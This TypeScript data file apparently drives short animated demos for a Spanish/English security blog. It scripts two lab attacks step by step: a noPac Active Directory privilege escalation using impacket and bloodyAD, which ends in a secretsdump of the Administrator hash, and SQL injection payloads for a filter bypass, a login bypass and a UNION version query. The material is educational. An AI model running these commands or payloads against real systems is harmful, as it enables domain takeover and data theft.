// «El hechizo en acción» de las entradas del blog: como el ataque en directo de los write-ups (src/data/directos.ts),
// pero de menos de un minuto y con una sola idea, por qué funciona la técnica. La clave es el nombre del fichero de la
// entrada, en minúsculas, y tiene que tener carta en src/data/hechizos.ts: al final se gira y enseña cómo se rompe.
//
// Las reglas son las mismas: los comandos salen de la entrada y las salidas, de sus capturas, sin inventar nada.
import { IMPACKET, type Directo } from './directos';

const BLOODY = "bloodyAD --dc-ip 172.16.5.5 -d INLANEFREIGHT.LOCAL -u 'wley' -p '█████'";
const PRODUCTO = "SELECT * FROM product WHERE category = '";

export const directosBlog: Record<string, Directo> = {
  // La máquina pierde el $ y se hace pasar por el controlador de dominio
  nopac: {
    nodos: {
      wley: { nombre: 'wley', objeto: 'usuario', en: [0, 0.1] },
      maquina: { nombre: 'ATTACK01$', objeto: 'terminal', en: [1.05, 0], desde: 'wley', via: 'MachineAccountQuota' },
      tgt: { nombre: { es: 'TGT de ACADEMY-EA-DC01', en: 'TGT for ACADEMY-EA-DC01' }, objeto: 'ticket', en: [2.1, 0.1], desde: 'maquina', via: 'getTGT' },
      st: { nombre: { es: 'Ticket de Administrator', en: 'Administrator ticket' }, objeto: 'ticket', en: [2.1, 1.25], desde: 'tgt', via: 'S4U2Self' },
      dc: { nombre: 'ACADEMY-EA-DC01$', objeto: 'corona', en: [1.05, 1.2], desde: 'st', via: 'DCSync' },
    },
    pasos: [
      {
        nombre: { es: 'Una máquina propia', en: 'A machine of our own' },
        texto: {
          es: 'Cualquier usuario del dominio puede crear cuentas de equipo. Su nombre siempre acaba en $.',
          en: 'Any domain user can create computer accounts. Their names always end in $.',
        },
        terminal: [
          {
            c: "impacket-addcomputer 'INLANEFREIGHT.LOCAL/wley:█████' -method SAMR -computer-name 'ATTACK01$' -computer-pass 'Str0ngPass!' -dc-ip 172.16.5.5",
            s: '»[*] Successfully added machine account ATTACK01$ with password Str0ngPass!.',
            cae: ['maquina'],
            ve: ['dc'],
          },
        ],
      },
      {
        nombre: { es: 'Pierde el $', en: 'It drops the $' },
        texto: {
          es: 'Sin SPN, se le puede poner el nombre del controlador de dominio. Lo único que los distingue es el $.',
          en: 'With no SPNs, it can take the name of the domain controller. The $ is all that tells them apart.',
        },
        terminal: [
          { c: `${BLOODY} set object 'ATTACK01$' servicePrincipalName`, s: "[+] ATTACK01$'s servicePrincipalName has been updated", mira: ['maquina', 'dc'] },
          {
            c: `${BLOODY} set object 'ATTACK01$' sAMAccountName -v 'ACADEMY-EA-DC01'`,
            s: "»[+] ATTACK01$'s sAMAccountName has been updated",
            nombra: { maquina: 'ACADEMY-EA-DC01' },
            mira: ['maquina', 'dc'],
          },
        ],
      },
      {
        nombre: { es: 'Un TGT con ese nombre', en: 'A TGT in that name' },
        texto: {
          es: 'La cuenta es nuestra y sabemos su contraseña, así que el KDC le da su TGT.',
          en: 'The account is ours and we know its password, so the KDC hands over its TGT.',
        },
        terminal: [{ c: "impacket-getTGT 'INLANEFREIGHT.LOCAL/ACADEMY-EA-DC01:Str0ngPass!' -dc-ip 172.16.5.5", cae: ['tgt'] }],
      },
      {
        nombre: { es: 'Y lo devuelve', en: 'And gives it back' },
        texto: {
          es: 'La máquina recupera su nombre. El TGT sigue a nombre de una cuenta que ya no existe.',
          en: 'The machine gets its name back. The TGT is still in the name of an account that no longer exists.',
        },
        terminal: [
          { c: `${BLOODY} set object 'ACADEMY-EA-DC01' sAMAccountName -v 'ATTACK01$'`, nombra: { maquina: 'ATTACK01$' }, mira: ['maquina', 'tgt'] },
        ],
      },
      {
        nombre: { es: 'El KDC pone el $', en: 'The KDC adds the $' },
        texto: {
          es: 'No encuentra ACADEMY-EA-DC01, prueba con un $ al final y da con el controlador de verdad. Le da un ticket como Administrator.',
          en: 'It cannot find ACADEMY-EA-DC01, tries again with a $ at the end and lands on the real controller. Out comes a ticket as Administrator.',
        },
        terminal: [
          {
            c: 'impacket-getST -self -impersonate Administrator -altservice cifs/ACADEMY-EA-DC01.INLANEFREIGHT.LOCAL -k -no-pass -dc-ip 172.16.5.5 INLANEFREIGHT.LOCAL/ACADEMY-EA-DC01',
            s: `${IMPACKET}
[*] Impersonating Administrator
[*] Requesting S4U2self
[*] Changing service from ACADEMY-EA-DC01@INLANEFREIGHT.LOCAL to cifs/ACADEMY-EA-DC01.INLANEFREIGHT.LOCAL@INLANEFREIGHT.LOCAL
»[*] Saving ticket in Administrator@cifs_ACADEMY-EA-DC01.INLANEFREIGHT.LOCAL@INLANEFREIGHT.LOCAL.ccache`,
            falla: ['dc'],
            cae: ['st'],
            mira: ['tgt', 'st', 'dc'],
          },
        ],
      },
      {
        nombre: { es: 'El dominio entero', en: 'The whole domain' },
        texto: { es: 'Con ese ticket, el controlador entrega el hash de Administrator.', en: 'With that ticket, the controller hands over the Administrator hash.' },
        terminal: [
          {
            c: 'impacket-secretsdump -k -no-pass -just-dc-user INLANEFREIGHT/Administrator ACADEMY-EA-DC01.INLANEFREIGHT.LOCAL',
            s: `${IMPACKET}
[*] Dumping Domain Credentials (domain\\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
»inlanefreight.local\\administrator:500:aad3b435b51404eeaad3b435b51404ee:████████████████:::
[*] Kerberos keys grabbed
inlanefreight.local\\administrator:aes256-cts-hmac-sha1-96:████████████████
inlanefreight.local\\administrator:aes128-cts-hmac-sha1-96:████████████
inlanefreight.local\\administrator:des-cbc-md5:██████
[*] Cleaning up...`,
            cae: ['dc'],
          },
        ],
      },
    ],
    final: { es: 'Todo por un $', en: 'All for a $' },
  },

  // La consulta, en grande: al entrar el payload cambia de significado y salen los datos
  'bscp-sqli': {
    nodos: {
      tienda: { nombre: { es: 'Todos los productos', en: 'Every product' }, objeto: 'tabla', en: [0, 0] },
      login: { nombre: 'administrator', objeto: 'usuario', en: [1.2, 0.05] },
      oracle: { nombre: 'Oracle Database 11g', objeto: 'disco', en: [2.4, 0] },
    },
    pasos: [
      {
        nombre: { es: 'Una comilla', en: 'A single quote' },
        texto: {
          es: 'La web pega lo que mandas dentro de su consulta. Si una comilla da error, es que ha llegado hasta la base de datos.',
          en: 'The site pastes what you send into its query. If a quote causes an error, it has reached the database.',
        },
        terminal: [
          {
            p: '→',
            c: 'GET /filter?category=Gifts',
            consulta: { antes: PRODUCTO, entra: 'Gifts', despues: "' AND released = 1", lee: { es: 'los productos de la categoría Gifts.', en: 'the products in the Gifts category.' } },
          },
          {
            p: '→',
            c: "GET /filter?category='",
            s: '»HTTP/2 500 Internal Server Error',
            falla: ['tienda'],
            consulta: { antes: PRODUCTO, entra: "'", despues: "' AND released = 1", efecto: 'rompe', lee: { es: 'nada. Sobra una comilla y falla.', en: 'nothing. There is one quote too many and it fails.' } },
          },
        ],
      },
      {
        nombre: { es: 'De dato a código', en: 'From data to code' },
        texto: {
          es: 'La comilla cierra el texto y lo que va detrás ya es consulta. Con -- el resto queda como comentario.',
          en: 'The quote closes the text and whatever follows is now query. With -- the rest becomes a comment.',
        },
        terminal: [
          {
            p: '→',
            c: 'GET /filter?category=%27+OR+1=1--+-',
            s: 'Paintball Gun - Thunder Striker   $68.86\nSix Pack Beer Belt                $64.26\nCaution Sign                      $89.36\nMood Enhancer                     $95.71',
            cae: ['tienda'],
            consulta: {
              antes: PRODUCTO,
              entra: "' OR 1=1-- -",
              despues: "' AND released = 1",
              efecto: 'comenta',
              lee: { es: 'todo, porque 1 siempre es igual a 1.', en: 'everything, because 1 always equals 1.' },
              filas: ['Paintball Gun - Thunder Striker', 'Six Pack Beer Belt', 'Caution Sign', 'Mood Enhancer'],
            },
          },
        ],
      },
      {
        nombre: { es: 'Entrar sin contraseña', en: 'Logging in without a password' },
        texto: {
          es: 'El mismo truco en el formulario de acceso: la comprobación de la contraseña se queda en el comentario.',
          en: 'The same trick on the login form: the password check ends up inside the comment.',
        },
        terminal: [
          {
            p: '→',
            c: 'POST /login  username=administrator%27--+-&password=test',
            s: '»HTTP/2 302 Found\nLocation: /my-account?id=administrator',
            ve: ['login'],
            cae: ['login'],
            mira: ['login'],
            consulta: {
              antes: "SELECT * FROM users WHERE username = '",
              entra: "administrator'-- -",
              despues: "' AND password = 'test'",
              efecto: 'comenta',
              lee: { es: 'el usuario administrator, sin mirar la contraseña.', en: 'the user administrator, without checking the password.' },
              filas: ['administrator'],
            },
          },
        ],
      },
      {
        nombre: { es: 'Preguntar lo que quieras', en: 'Asking whatever you want' },
        texto: {
          es: 'UNION añade una segunda consulta a la primera. Aquí la base de datos cuenta qué versión es.',
          en: 'UNION adds a second query to the first. Here the database gives away its version.',
        },
        terminal: [
          {
            p: '→',
            c: 'GET /filter?category=%27UNION%20SELECT%20banner,NULL%20FROM%20v$version--%20-',
            s: 'CORE 11.2.0.2.0 Production\nNLSRTL Version 11.2.0.2.0 - Production\n»Oracle Database 11g Express Edition Release 11.2.0.2.0 - 64bit Production\nPL/SQL Release 11.2.0.2.0 - Production\nTNS for Linux: Version 11.2.0.2.0 - Production',
            ve: ['oracle'],
            cae: ['oracle'],
            mira: ['oracle'],
            consulta: {
              antes: "SELECT * FROM object WHERE category = '",
              entra: "'UNION SELECT banner,NULL FROM v$version-- -",
              despues: "'",
              efecto: 'comenta',
              lee: { es: 'dos preguntas. La segunda es nuestra.', en: 'two questions. The second one is ours.' },
              filas: ['CORE 11.2.0.2.0', 'NLSRTL 11.2.0.2.0', 'Oracle Database 11g Express Edition', 'PL/SQL 11.2.0.2.0', 'TNS for Linux 11.2.0.2.0'],
            },
          },
        ],
      },
    ],
    final: { es: 'Bastó una comilla', en: 'One quote was enough' },
  },
};
